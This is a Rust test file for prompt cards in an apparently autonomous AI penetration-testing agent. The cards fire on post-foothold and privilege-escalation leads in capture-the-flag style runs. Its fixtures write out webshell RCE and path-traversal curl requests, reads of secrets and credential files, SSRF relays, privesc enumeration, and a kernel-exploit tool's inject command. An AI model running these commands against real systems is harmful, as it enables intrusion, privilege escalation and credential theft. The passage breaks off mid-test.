//! Deep-lateral / privilege-escalation imprint cards shipped under
//! `skills/cyber-container/imprints/`: post-foothold re-enumeration (relaxed triggers,
//! batched inventory suppression) and the privesc/escape triage card.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use serde_json::json;

use super::*;

const REENUM: &str = "post-foothold-reenum.yaml";
const TRIAGE: &str = "privesc-and-escape-triage.yaml";
const EXPLOIT_LOOKUP: &str = "privesc-exploit-lookup.yaml";
const INTERNAL_BOUNDARY: &str = "internal-service-boundary-audit.yaml";

#[derive(serde::Deserialize)]
struct ImprintFile {
    imprints: Vec<SkillImprintSpec>,
}

fn load_single(rel: &str) -> SkillImprintSpec {
    let path: PathBuf = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../skills/cyber-container/imprints")
        .join(rel);
    let raw = std::fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("failed to read {}: {e}", path.display()));
    let parsed: ImprintFile =
        yaml_serde::from_str(&raw).unwrap_or_else(|e| panic!("valid {rel}: {e}"));
    assert_eq!(parsed.imprints.len(), 1, "{rel} must hold exactly one card");
    parsed.imprints.into_iter().next().unwrap()
}

fn coord_for(rel: &str) -> RecencyImprintCoordinator {
    let spec = load_single(rel);
    RecencyImprintCoordinator::new(
        compile_skill_imprints("cyber-container", std::slice::from_ref(&spec)),
        ImprintCoordinatorConfig::default(),
    )
}

/// Runs one `bash_pty` command and reports whether a card rendered on the next turn.
fn fires(coord: &mut RecencyImprintCoordinator, command: &str, output: &str) -> bool {
    exec(coord, "bash_pty", &json!({"command": command}), output);
    !coord.render_for_turn(false, None).is_empty()
}

fn exec(
    coord: &mut RecencyImprintCoordinator,
    tool_name: &str,
    arguments: &serde_json::Value,
    output: &str,
) {
    let empty_meta = BTreeMap::new();
    coord.on_tool_executed(ImprintToolOutcome {
        tool_name,
        arguments,
        output_content: output,
        output_metadata: &empty_meta,
        offloaded_path: None,
        is_error: false,
        ledger_delta: false,
    });
}

#[test]
fn post_foothold_reenum_relaxed_triggers_fire_on_bannerless_identity_and_partial_flags() {
    let spec = load_single(REENUM);
    // Relaxed trigger stays target-scoped and per-host capped (unchanged contract).
    assert_eq!(spec.suppression_scope, SuppressionScope::Target);
    assert_eq!(spec.max_fires_per_session, Some(2));

    // Banner-less SSH: only the first-contact trust line reveals a new remote host.
    let mut coord = coord_for(REENUM);
    assert!(fires(
        &mut coord,
        "ssh ops@10.0.0.11 'hostname'",
        "Warning: Permanently added '10.0.0.11' (ED25519) to the list of known hosts.\nweb-01\n"
    ));

    // Webshell / RCE identity in either order (service user <-> hostname).
    let mut coord = coord_for(REENUM);
    assert!(fires(
        &mut coord,
        "curl -s http://10.0.0.12/c.php -d 'c=whoami; hostname'",
        "www-data\n7f1c9e2b3a4d\n"
    ));
    let mut coord = coord_for(REENUM);
    assert!(fires(
        &mut coord,
        "curl -s http://10.0.0.13/c.php -d 'c=cat /etc/hostname; id -un'",
        "a91be3c2-d7f0\nroot\r\n"
    ));

    // Short hostnames with trailing digits/hyphens (`web1`, `dc01`, `srv-1`) also match.
    for (host, user) in [("web1", "www-data"), ("dc01", "root"), ("srv-1", "nginx")] {
        let mut coord = coord_for(REENUM);
        assert!(
            fires(
                &mut coord,
                "curl -s http://10.0.0.15/c.php -d 'c=whoami; hostname'",
                &format!("{user}\n{host}\n")
            ),
            "must fire for short hostname `{host}`"
        );
    }

    // `/etc/passwd`-format line (file read or command output).
    let mut coord = coord_for(REENUM);
    assert!(fires(
        &mut coord,
        "curl -s 'http://10.0.0.14/read?file=/etc/passwd'",
        "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
    ));

    // Multiline pretty-printed partial flag receipt also triggers stage-2 inventory nudge.
    let mut coord = coord_for(REENUM);
    assert!(fires(
        &mut coord,
        "tsec-submit 'flag{stage_1_pretty}'",
        "{\n  \"ok\": true,\n  \"correct\": true,\n  \"all_solved\": false\n}\n"
    ));

    // Partial flag confirmation = stage-2 progression signal; card must push batched inventory.
    let mut coord = coord_for(REENUM);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "tsec-submit 'flag{stage_1}'"}),
        r#"{"ok": true, "correct": true, "newly_confirmed": true, "awarded": 100, "correct_flag_count": 2, "total_flag_count": 6, "cumulative_score": 200.0, "all_solved": false}"#,
    );
    let cards = coord.render_for_turn(false, None);
    assert_eq!(cards.len(), 1);
    for needle in [
        "sudo -l",
        "/etc/resolv.conf",
        "/opt/tool/pspy64",
        "/opt/tool/lse.sh",
        "/opt/tool/deepce.sh",
        "/opt/tool/pcx",
        "skill_load",
        "deep-lateral-privesc",
        "network-identity-host-audit",
        "web-protocol-logic",
        "QIOQIO_FRONTIER_SINK",
    ] {
        assert!(cards[0].contains(needle), "card must mention {needle}");
    }
}

#[test]
fn post_foothold_reenum_stays_silent_on_local_listings_and_completed_flags() {
    // `ls /` on the local runner: `proc\nroot\nrun` must not read as "identity + hostname".
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "ls /",
        "bin\nboot\ndev\netc\nhome\nlib\nmedia\nmnt\nopt\nproc\nroot\nrun\nsbin\nsrv\ntmp\nusr\nvar\n"
    ));

    // A bare username with no adjacent hostname line is not a foothold signal.
    let mut coord = coord_for(REENUM);
    assert!(!fires(&mut coord, "whoami", "www-data\n"));

    // Wrong flag / fully solved receipt: no stage-2 nudge.
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "tsec-submit 'flag{nope}'",
        r#"{"ok": true, "correct": false, "newly_confirmed": false, "awarded": 0, "correct_flag_count": 2, "total_flag_count": 6, "cumulative_score": 200.0, "all_solved": false}"#
    ));
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "tsec-submit 'flag{last}'",
        r#"{"ok": true, "correct": true, "newly_confirmed": true, "awarded": 100, "correct_flag_count": 6, "total_flag_count": 6, "cumulative_score": 600.0, "all_solved": true}"#
    ));
}

#[test]
fn post_foothold_reenum_inventory_batches_suppress_their_target_only() {
    // Batch-1 style command that lands the foothold AND inventories in one go: never
    // double-nudges, and marks that host as inventoried.
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "ssh user@172.20.0.9 'hostname; id; cat /etc/hosts /etc/resolv.conf; ip -4 addr; ip route; ss -tlnp'",
        "web-01\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\nLISTEN 0 128 127.0.0.1:8080\n"
    ));
    assert!(
        coord.rule_states()[0]
            .suppressed_targets
            .contains("172.20.0.9")
    );

    // Batch-2 style privesc screen with foothold-shaped output: same behaviour.
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "ssh user@172.20.0.10 'sudo -l; find / -perm -4000 -type f; grep CapEff /proc/self/status'",
        "uid=33(www-data) gid=33(www-data)\n/usr/bin/sudo\nCapEff:\t00000000a80425fb\n"
    ));
    assert!(
        coord.rule_states()[0]
            .suppressed_targets
            .contains("172.20.0.10")
    );

    // Delivered enumerators (lse/pspy/deepce/linpeas) count as handled inventory too.
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "ssh user@172.20.0.11 /opt/tool/lse.sh -l 1",
        "uid=33(www-data) gid=33(www-data)\n"
    ));
    assert!(
        coord.rule_states()[0]
            .suppressed_targets
            .contains("172.20.0.11")
    );

    // Delivered `pcx probe` counts as handled inventory as well (any pcx subcommand).
    let mut coord = coord_for(REENUM);
    assert!(!fires(
        &mut coord,
        "ssh user@172.20.0.12 '/tmp/pcx probe'",
        "uid=33(www-data) gid=33(www-data)\nwrite backends:\n  dirtywrap  CVE-2026-145930 (Dirty Wrap) : available\n"
    ));
    assert!(
        coord.rule_states()[0]
            .suppressed_targets
            .contains("172.20.0.12")
    );
}

#[test]
fn privesc_escape_triage_fires_only_on_explicit_leads() {
    let spec = load_single(TRIAGE);
    assert_eq!(spec.id, "container_privesc_escape_triage");

    // Passwordless sudo.
    let mut coord = coord_for(TRIAGE);
    assert!(fires(
        &mut coord,
        "ssh user@10.0.0.21 'sudo -l'",
        "User www-data may run the following commands on web:\n    (root) NOPASSWD: /usr/bin/tar\n"
    ));

    // Live container runtime socket (positive listing), privileged capability mask, projected
    // service-account volume, abusable SUID binary, and a custom-root cron job.
    for (command, output) in [
        (
            "ls -la /var/run/docker.sock",
            "srwxrwxrwx 1 root root 0 Dec 16 10:00 /var/run/docker.sock\n",
        ),
        (
            "grep CapEff /proc/self/status",
            "CapEff:\t000001ffffffffff\n",
        ),
        (
            "grep CapPrm /proc/self/status",
            "CapPrm:\t000001ffffffffff\n",
        ),
        (
            "find /var/run/secrets -maxdepth 3",
            "/var/run/secrets/kubernetes.io/serviceaccount/token\n",
        ),
        (
            "ls -la /var/run/secrets/kubernetes.io/serviceaccount",
            "lrwxrwxrwx 1 root root   20 token -> ..data/token\nlrwxrwxrwx 1 root root   25 namespace -> ..data/namespace\n",
        ),
        (
            "find / -perm -4000 -type f -exec ls -ld {} +",
            "-rwsr-xr-x 1 root root 12345 Jan  1 00:00 /usr/bin/find\n-rwsr-xr-x 1 root root 45678 Jan  1 00:00 /usr/bin/sudo\n",
        ),
        (
            "cat /etc/crontab",
            "17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n*/2 * * * * root /opt/scripts/backup.sh\n",
        ),
        (
            "cat /etc/cron.d/nightly",
            "0 2 * * 1-5 root bash /opt/backup.sh\n",
        ),
        (
            "cat /etc/hosts",
            "127.0.0.1 localhost\n172.20.0.5 api internal-api\n",
        ),
        (
            "cat /etc/hosts",
            "10.0.0.5 db.internal db\n",
        ),
        (
            "getcap -r / 2>/dev/null",
            "/usr/bin/python3.10 cap_setuid=ep\n",
        ),
        (
            "getcap -r / 2>/dev/null",
            "/usr/bin/tar = cap_dac_read_search+ep\n",
        ),
        (
            "whoami /priv",
            "SeImpersonatePrivilege        Impersonate a client after authentication Enabled\n",
        ),
    ] {
        let mut coord = coord_for(TRIAGE);
        assert!(
            fires(&mut coord, command, output),
            "must fire for `{command}` output"
        );
    }

    // Miss messages, stock capability masks, stock cron entries, and plain listings stay silent.
    for (command, output) in [
        (
            "ls -la /var/run/docker.sock",
            "ls: cannot access '/var/run/docker.sock': No such file or directory\n",
        ),
        (
            "ls -la /run/containerd/containerd.sock",
            "ls: cannot access '/run/containerd/containerd.sock': No such file or directory\n",
        ),
        (
            "grep CapEff /proc/self/status",
            "CapEff:\t00000000a80425fb\n",
        ),
        (
            "cat /etc/crontab",
            "17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n25 6\t* * *\troot\ttest -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )\n",
        ),
        (
            "ls /",
            "bin\nboot\ndev\netc\nhome\nlib\nopt\nproc\nroot\nrun\nusr\nvar\n",
        ),
        (
            "grep Cap /proc/self/status",
            "CapPrm:\t0000000000000000\nCapEff:\t0000000000000000\nCapBnd:\t000001ffffffffff\n",
        ),
        (
            "which python3 nmap gdb find",
            "/usr/bin/python3\n/usr/bin/nmap\n/usr/bin/gdb\n/usr/bin/find\n",
        ),
        (
            "ip route",
            "default via 172.17.0.1 dev eth0\n172.17.0.0/16 dev eth0 proto kernel scope link src 172.17.0.2\n",
        ),
        (
            "ip neigh",
            "172.17.0.1 dev eth0 lladdr 02:42:ac:11:00:01 REACHABLE\n",
        ),
        (
            "which curl wget nc",
            "/usr/bin/curl\n/usr/bin/wget\n/usr/bin/nc\n",
        ),
    ] {
        let mut coord = coord_for(TRIAGE);
        assert!(
            !fires(&mut coord, command, output),
            "must stay silent for `{command}` output"
        );
    }

    // Card content: on-demand appendix, offline GTFOBins/LOLBAS lookup, and deliverable enumerators.
    let mut coord = coord_for(TRIAGE);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "id"}),
        "uid=1000(dev) gid=1000(dev) groups=1000(dev),988(docker)\n",
    );
    let cards = coord.render_for_turn(false, None);
    assert_eq!(cards.len(), 1);
    for needle in [
        "deep-lateral-privesc",
        "kb-search gtfobins",
        "kb-search lolbas",
        "searchsploit --disable-colour --cve",
        "/opt/tool/pspy64",
        "/opt/tool/lse.sh",
        "/opt/tool/deepce.sh",
        "/opt/tool/les.sh",
    ] {
        assert!(cards[0].contains(needle), "card must mention {needle}");
    }
}

#[test]
fn privesc_exploit_lookup_fires_on_local_cves_and_cancels_on_searchsploit_or_kb_search() {
    let spec = load_single(EXPLOIT_LOOKUP);
    assert_eq!(spec.id, "container_privesc_exploit_lookup");
    assert_eq!(spec.suppression_scope, SuppressionScope::RollingWindow);
    assert_eq!(spec.suppress_window_turns, Some(10));
    assert_eq!(spec.max_fires_per_session, Some(3));

    // Positive triggers: les.sh/linpeas CVE hits + vulnerable local binary versions.
    for (command, output) in [
        (
            "ssh user@10.0.0.41 '/tmp/les.sh'",
            "[+] [CVE-2022-0847] dirtypipe\n   Details: https://dirtypipe.cm4all.com/\n   Exposure: highly probable\n",
        ),
        (
            "ssh user@10.0.0.41 '/tmp/les.sh'",
            "   Exposure: probable\n   Tags: ubuntu=20.04\n",
        ),
        (
            "ssh user@10.0.0.41 'sudo -V | head -2'",
            "Sudo version 1.8.31\nSudoers policy plugin version 1.8.31\n",
        ),
        (
            "ssh user@10.0.0.41 'pkexec --version'",
            "pkexec version 0.105\n",
        ),
    ] {
        let mut coord = coord_for(EXPLOIT_LOOKUP);
        exec(&mut coord, "bash_pty", &json!({"command": command}), output);
        let cards = coord.render_for_turn(false, None);
        assert_eq!(cards.len(), 1, "must fire for `{command}` output");
        for needle in [
            "searchsploit --disable-colour --cve",
            "searchsploit -m",
            "kb-search",
            "musl-gcc -static",
        ] {
            assert!(cards[0].contains(needle), "card must mention {needle}");
        }
    }

    // Negative cases: web nuclei CVE hits and patched modern sudo/pkexec must stay silent.
    for (command, output) in [
        (
            "nuclei -u http://10.0.0.41",
            "[CVE-2023-22515] [http] [critical] http://10.0.0.41/setup/setupadministrator.action\n",
        ),
        (
            "sudo -V | head -2",
            "Sudo version 1.9.16p2\n",
        ),
        (
            "pkexec --version",
            "pkexec version 125\n",
        ),
    ] {
        let mut coord = coord_for(EXPLOIT_LOOKUP);
        assert!(
            !fires(&mut coord, command, output),
            "must stay silent for `{command}` output"
        );
    }

    // Running `searchsploit` cancels the active card and opens the rolling quiet window.
    let mut coord = coord_for(EXPLOIT_LOOKUP);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "ssh user@10.0.0.41 '/tmp/les.sh'"}),
        "[+] [CVE-2022-0847] dirtypipe\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 1);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "searchsploit --disable-colour --cve 2022-0847"}),
        "Linux Kernel 5.8 < 5.16.11 - Local Privilege Escalation (DirtyPipe) | linux/local/50808.c\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 0);
    assert!(coord.render_for_turn(false, None).is_empty());

    // Early generic web `kb-search nginx` must NOT suppress later privesc triage.
    let mut triage = coord_for(TRIAGE);
    exec(
        &mut triage,
        "bash_pty",
        &json!({"command": "kb-search nginx 1.18 --limit 8"}),
        "/opt/cheatsheet/hacktricks/nginx.md\n",
    );
    assert!(triage.render_for_turn(false, None).is_empty());
    assert!(fires(
        &mut triage,
        "ssh user@10.0.0.42 'getcap -r /'",
        "/usr/bin/python3.10 cap_setuid=ep\n"
    ));
}

#[test]
fn privesc_escape_triage_cancels_once_handled_and_rearms_after_quiet_window() {
    let spec = load_single(TRIAGE);
    assert_eq!(spec.id, "container_privesc_escape_triage");
    // "Handled" commands carry no target id: a rolling quiet window, not per-target suppression.
    assert_eq!(spec.suppression_scope, SuppressionScope::RollingWindow);
    assert_eq!(spec.suppress_window_turns, Some(12));
    assert_eq!(spec.max_fires_per_session, Some(4));

    let mut coord = coord_for(TRIAGE);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "ssh user@10.0.0.31 'sudo -l'"}),
        "    (root) NOPASSWD: ALL\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 1);

    // Looking up the exact abuse command (no target id in it) cancels the still-active card
    // and opens the quiet window at turn 0.
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "kb-search gtfobins sudo find"}),
        "/opt/cheatsheet/GTFOBins/_gtfobins/find\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 0);
    assert_eq!(coord.rule_states()[0].last_suppressed_turn, Some(0));
    assert!(coord.render_for_turn(false, None).is_empty()); // -> turn 1

    // Inside the window even a brand-new lead on another host stays silent.
    assert!(!fires(
        &mut coord,
        "ssh user@10.0.0.33 'cat /etc/sudoers'",
        "root\tALL=(ALL) NOPASSWD: ALL\n"
    )); // -> turn 2

    // Turn 12: `12 - 0 >= 12`, the card is armed again (no cooldown was ever set)...
    for _ in 0..10 {
        assert!(coord.render_for_turn(false, None).is_empty());
    }
    assert_eq!(coord.rule_states()[0].cooldown_left, 0);

    // ...so only the handled-args path keeps a dedicated enumerator's rich output from firing.
    assert!(!fires(
        &mut coord,
        "ssh user@10.0.0.31 '/tmp/lse.sh -l 1'",
        "sudo perms: (root) NOPASSWD: /usr/bin/find\nsrwxrwxrwx /var/run/docker.sock\n"
    )); // window re-opened at turn 12 -> turn 13

    // Loading the appendix is a non-shell tool: its serialized arguments must cancel as well.
    exec(
        &mut coord,
        "skill_load",
        &json!({"name": "cyber-container", "section": "appendix", "appendix_name": "deep-lateral-privesc"}),
        "## 1. Linux\nsudo -l -> NOPASSWD | /var/run/docker.sock | CapEff: 000001ffffffffff\n",
    );
    assert!(coord.render_for_turn(false, None).is_empty()); // window re-opened at turn 13 -> turn 14

    // Once the window lapses (turn >= 25) a fresh lead fires again (2nd of 4 session fires).
    for _ in 0..11 {
        assert!(coord.render_for_turn(false, None).is_empty());
    }
    assert!(fires(
        &mut coord,
        "ssh user@10.0.0.32 'ls -la /var/run/docker.sock'",
        "srwxrwxrwx 1 root root 0 Jan  1 00:00 /var/run/docker.sock\n"
    ));
}

#[test]
fn privesc_escape_triage_fires_on_pcx_probe_findings_and_cancels_on_pcx_actions() {
    // `pcx probe` findings — a usable page-cache write backend and the K8s `[POD]`/`[NODE]`
    // environment labels — are explicit privesc/escape leads. Probe is deliberately absent from
    // the handled list, so running the tool never suppresses its own trigger.
    let mut coord = coord_for(TRIAGE);
    assert!(fires(
        &mut coord,
        "NO_COLOR=1 ./pcx probe",
        "text cave            : va=0x17b100 foff=0x17b100 size=3840 (need 364)\n\nwrite backends:\n  dirtywrap  CVE-2026-145930 (Dirty Wrap) : available\n  afalg      CVE-2026-31431  (Copy Fail) : unavailable (algif_aead/authencesn bind failed)\n  dirtyfrag  CVE-2026-43284  (Dirty Frag) : unavailable (unprivileged user/net namespace blocked)\n\ndry-run              : OK\n"
    ));

    // ANSI-colored variant (`pcx` colors its output even when piped unless NO_COLOR=1): the
    // optional `\x1b[32m` between `: ` and `available` is absorbed; green-only, so the red
    // `unavailable` lines still never match.
    let mut coord = coord_for(TRIAGE);
    assert!(fires(
        &mut coord,
        "/opt/tool/pcx probe",
        "write backends:\n  \u{1b}[1mdirtywrap \u{1b}[0m \u{1b}[36mCVE-2026-145930 (Dirty Wrap)\u{1b}[0m : \u{1b}[31munavailable\u{1b}[0m (tls ULP not usable)\n  \u{1b}[1mafalg     \u{1b}[0m \u{1b}[36mCVE-2026-31431  (Copy Fail)\u{1b}[0m : \u{1b}[31munavailable\u{1b}[0m (algif_aead/authencesn bind failed)\n  \u{1b}[1mdirtyfrag \u{1b}[0m \u{1b}[36mCVE-2026-43284  (Dirty Frag)\u{1b}[0m : \u{1b}[32mavailable\u{1b}[0m\n\ndry-run              : \u{1b}[32mOK\u{1b}[0m\n"
    ));

    // Kubernetes environment labels (either role) are lateral-movement leads.
    for env_line in [
        "environment          : \u{1b}[1m[POD]\u{1b}[0m kubernetes pod (namespace=default serviceaccount=present apiserver=10.96.0.1:443)\nk8s hint             : pcx k8s --backend dirtywrap   (lhost/lport auto-detected)\n",
        "environment          : \u{1b}[1m\u{1b}[33m[NODE]\u{1b}[0m kubernetes node\u{1b}[0m [kubelet, static-pod-manifests]\n",
    ] {
        let mut coord = coord_for(TRIAGE);
        assert!(
            fires(&mut coord, "/opt/tool/pcx probe", env_line),
            "must fire for `{env_line}`"
        );
    }

    // All-unavailable probe output, `[NONE]`, cave-too-small errors, and empty runs stay silent.
    for (command, output) in [
        (
            "NO_COLOR=1 ./pcx probe",
            "libc                 : /usr/lib/x86_64-linux-gnu/libc.so.6\nenvironment          : [NONE] not kubernetes (no serviceaccount env/files, no kubelet)\n\nwrite backends:\n  dirtywrap  CVE-2026-145930 (Dirty Wrap) : unavailable (tls ULP not usable)\n  afalg      CVE-2026-31431  (Copy Fail) : unavailable (algif_aead/authencesn bind failed)\n  dirtyfrag  CVE-2026-43284  (Dirty Frag) : unavailable (unprivileged user/net namespace blocked)\n\ndry-run              : OK\n",
        ),
        (
            "./pcx probe",
            "[-] text cave too small: need 364, have 320\n",
        ),
        (
            "node app.js",
            "[node] listening on :3000\n[Node] rendered graph component\n[pod] podcast feed loaded\n",
        ),
        ("./pcx", ""),
    ] {
        let mut coord = coord_for(TRIAGE);
        assert!(
            !fires(&mut coord, command, output),
            "must stay silent for `{command}` output"
        );
    }

    // Acting on the lead (inject/lpe/k8s/restore) cancels the active card and opens the quiet
    // window; the card body carries the pcx playbook.
    let mut coord = coord_for(TRIAGE);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "NO_COLOR=1 ./pcx probe"}),
        "write backends:\n  dirtywrap  CVE-2026-145930 (Dirty Wrap) : available\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 1);
    let cards = coord.render_for_turn(false, None);
    assert_eq!(cards.len(), 1);
    for needle in [
        "/opt/tool/pcx",
        "NO_COLOR=1 ./pcx probe",
        "pcx inject",
        "pcx lpe",
        "pcx k8s",
        "deep-lateral-privesc",
    ] {
        assert!(cards[0].contains(needle), "card must mention {needle}");
    }
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "./pcx inject --lhost 172.20.0.9 --backend dirtywrap"}),
        "[*] libc=/usr/lib/x86_64-linux-gnu/libc.so.6 cave=3840 gate=0x1e1ff8 hook_len=364 backend=dirtywrap [CVE-2026-145930 (Dirty Wrap)]\n[+] hook active; waiting for same-layer read() call-backs\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 0);
    assert!(coord.render_for_turn(false, None).is_empty());
    // Re-probing inside the quiet window stays silent.
    assert!(!fires(
        &mut coord,
        "NO_COLOR=1 ./pcx probe",
        "write backends:\n  dirtywrap  CVE-2026-145930 (Dirty Wrap) : available\n"
    ));
}

#[test]
fn internal_service_boundary_audit_fires_on_topology_and_dataplane_artifacts_only() {
    let spec = load_single(INTERNAL_BOUNDARY);
    assert_eq!(spec.id, "container_internal_service_boundary_audit");
    assert_eq!(spec.suppression_scope, SuppressionScope::RollingWindow);
    assert_eq!(spec.suppress_window_turns, Some(10));
    assert_eq!(spec.max_fires_per_session, Some(3));

    // Positive triggers: reverse-proxy upstreams/directives, internal vhosts, DB/cache/broker
    // connection URIs, and internal secrets/config service endpoints.
    for (command, output) in [
        (
            "cat /etc/nginx/conf.d/default.conf",
            "location /api/ {\n    proxy_pass http://api:8080;\n}\n",
        ),
        (
            "cat /etc/nginx/nginx.conf",
            "upstream backend_pool {\n    server api-svc:8080;\n}\n",
        ),
        (
            "cat /etc/nginx/sites-enabled/internal",
            "server {\n    listen 8080;\n    server_name admin.internal;\n}\n",
        ),
        (
            "env",
            "DATABASE_URL=postgres://app:secret@pg:5432/prod\n",
        ),
        (
            "env",
            "REDIS_URL=redis://:cachepass@redis:6379/0\n",
        ),
        (
            "cat /app/.env",
            "MYSQL_URI=mysql://app:pw@mysql-db:3306/app\n",
        ),
        (
            "cat /app/.env",
            "BROKER_URL=amqp://worker:pw@rabbitmq:5672/%2f\n",
        ),
        (
            "cat /app/.env",
            "MONGO_URI=mongodb://mongo-primary:27017/app\n",
        ),
        (
            "env",
            "VAULT_ADDR=http://vault:8200\n",
        ),
        (
            "env",
            "CONSUL_HTTP_ADDR=http://consul:8500\n",
        ),
        (
            "env",
            "ETCDCTL_ENDPOINTS=http://etcd:2379\n",
        ),
    ] {
        let mut coord = coord_for(INTERNAL_BOUNDARY);
        exec(&mut coord, "bash_pty", &json!({"command": command}), output);
        let cards = coord.render_for_turn(false, None);
        assert_eq!(cards.len(), 1, "must fire for `{command}` output: {output}");
        for needle in [
            "skill_load",
            "network-identity-host-audit",
            "deep-lateral-privesc",
            "kb-search",
            "QIOQIO_FRONTIER_SINK",
        ] {
            assert!(cards[0].contains(needle), "card must mention {needle}");
        }
    }

    // Negative cases: generic directory listings, plain external URLs, bare loopback addresses,
    // and stock shell environments must stay silent.
    for (command, output) in [
        (
            "ls /",
            "bin\nboot\ndev\netc\nhome\nlib\nopt\nproc\nroot\nrun\nusr\nvar\n",
        ),
        (
            "curl -s http://example.com/",
            "<html><title>Example Domain</title><a href=\"http://example.com/\">more</a></html>\n",
        ),
        (
            "echo 127.0.0.1",
            "127.0.0.1\n",
        ),
        (
            "curl -i http://localhost:8080/",
            "HTTP/1.1 200 OK\nServer: nginx/1.24.0\n\nlocalhost ok\n",
        ),
        (
            "env",
            "PATH=/usr/local/sbin:/usr/local/bin:/usr/bin:/bin\nHOME=/root\nPWD=/app\n",
        ),
    ] {
        let mut coord = coord_for(INTERNAL_BOUNDARY);
        assert!(
            !fires(&mut coord, command, output),
            "must stay silent for `{command}` output: {output}"
        );
    }
}

#[test]
fn internal_service_boundary_audit_cancels_on_appendix_or_kb_search_and_rearms_after_window() {
    let mut coord = coord_for(INTERNAL_BOUNDARY);
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "cat /etc/nginx/conf.d/default.conf"}),
        "proxy_pass http://api:8080;\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 1);

    // Loading the Stage-3 boundary appendix cancels the active card and opens the rolling quiet window.
    exec(
        &mut coord,
        "skill_load",
        &json!({
            "name": "cyber-container",
            "section": "appendix",
            "appendix_name": "network-identity-host-audit"
        }),
        "## 4. Multi-Container Application & Data-Plane Trust Boundaries\nproxy_pass http://api:8080\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 0);
    assert_eq!(coord.rule_states()[0].last_suppressed_turn, Some(0));
    assert!(coord.render_for_turn(false, None).is_empty()); // -> turn 1

    // Inside the 10-turn rolling window, a new lead stays silent.
    assert!(!fires(
        &mut coord,
        "env",
        "VAULT_ADDR=http://vault:8200\n"
    )); // -> turn 2

    // Turn 10 (`10 - 0 >= 10`): window elapsed, fresh lead fires (2nd of 3 session fires).
    for _ in 0..8 {
        assert!(coord.render_for_turn(false, None).is_empty());
    }
    assert!(fires(
        &mut coord,
        "env",
        "DATABASE_URL=postgres://app:pw@pg:5432/prod\n"
    ));

    // Topic-relevant `kb-search` cancels an active card and never self-triggers on its own output.
    let mut coord_kb = coord_for(INTERNAL_BOUNDARY);
    exec(
        &mut coord_kb,
        "bash_pty",
        &json!({"command": "env"}),
        "REDIS_URL=redis://:pw@redis:6379/0\n",
    );
    assert_eq!(coord_kb.rule_states()[0].remaining_turns, 1);
    exec(
        &mut coord_kb,
        "bash_pty",
        &json!({"command": "kb-search redis --limit 8"}),
        "/opt/cheatsheet/redis.md: redis://:pass@redis:6379/0\n",
    );
    assert_eq!(coord_kb.rule_states()[0].remaining_turns, 0);
    assert_eq!(coord_kb.rule_states()[0].last_suppressed_turn, Some(0));
    assert!(coord_kb.render_for_turn(false, None).is_empty());

    // Unrelated early `kb-search` must NOT suppress a later internal data-plane lead.
    let mut coord_unrelated = coord_for(INTERNAL_BOUNDARY);
    exec(
        &mut coord_unrelated,
        "bash_pty",
        &json!({"command": "kb-search xss --limit 8"}),
        "/opt/cheatsheet/xss.md\n",
    );
    assert!(coord_unrelated.render_for_turn(false, None).is_empty());
    assert!(fires(
        &mut coord_unrelated,
        "env",
        "VAULT_ADDR=http://vault:8200\n"
    ));
}

#[test]
fn file_read_source_audit_unblocks_lfi_via_args_regex_and_ignores_local_cat() {
    // Previously deadlocked: `../` is in the command arguments while output only has `/etc/passwd`.
    for (command, output) in [
        (
            "curl -s 'http://10.0.0.5/read?file=../../../../etc/passwd'",
            "root:x:0:0:root:/root:/bin/bash\n",
        ),
        (
            "curl -s 'http://10.0.0.5/download?path=/app/.env'",
            "SECRET_KEY=super_secret_signing_key\n",
        ),
        (
            "curl -s -X POST http://10.0.0.5/view -d '{\"file\":\"../main.py\"}'",
            "from fastapi import FastAPI\napp = FastAPI()\n",
        ),
    ] {
        let mut coord = coord_for("file-read-source-audit.yaml");
        exec(&mut coord, "bash_pty", &json!({"command": command}), output);
        let cards = coord.render_for_turn(false, None);
        assert_eq!(cards.len(), 1, "must fire for remote LFI `{command}`");
        assert!(cards[0].contains("web-protocol-logic"));
    }

    // Local `cat /etc/hosts` without any LFI/traversal/HTTP file parameter stays silent.
    let mut coord = coord_for("file-read-source-audit.yaml");
    assert!(!fires(
        &mut coord,
        "cat /etc/hosts",
        "127.0.0.1 localhost\n"
    ));
}

#[test]
fn widened_triage_gates_and_scoped_skill_load_cancellation_work() {
    // 1. POST JSON internal relay & internal service-name relay trigger `intranet-tunnel-first`.
    for (ctx, cmd) in [
        (
            "Found internal host 172.20.0.5",
            r#"curl -s -X POST http://10.0.0.5/proxy -d '{"url":"http://172.20.0.5:8080/admin"}'"#,
        ),
        (
            "Upstream host vault.internal resolved",
            r#"curl -s -X POST http://10.0.0.5/fetch -d '{"target":"http://vault.internal:8200/v1/sys/health"}'"#,
        ),
    ] {
        let mut coord = coord_for("intranet-tunnel-first.yaml");
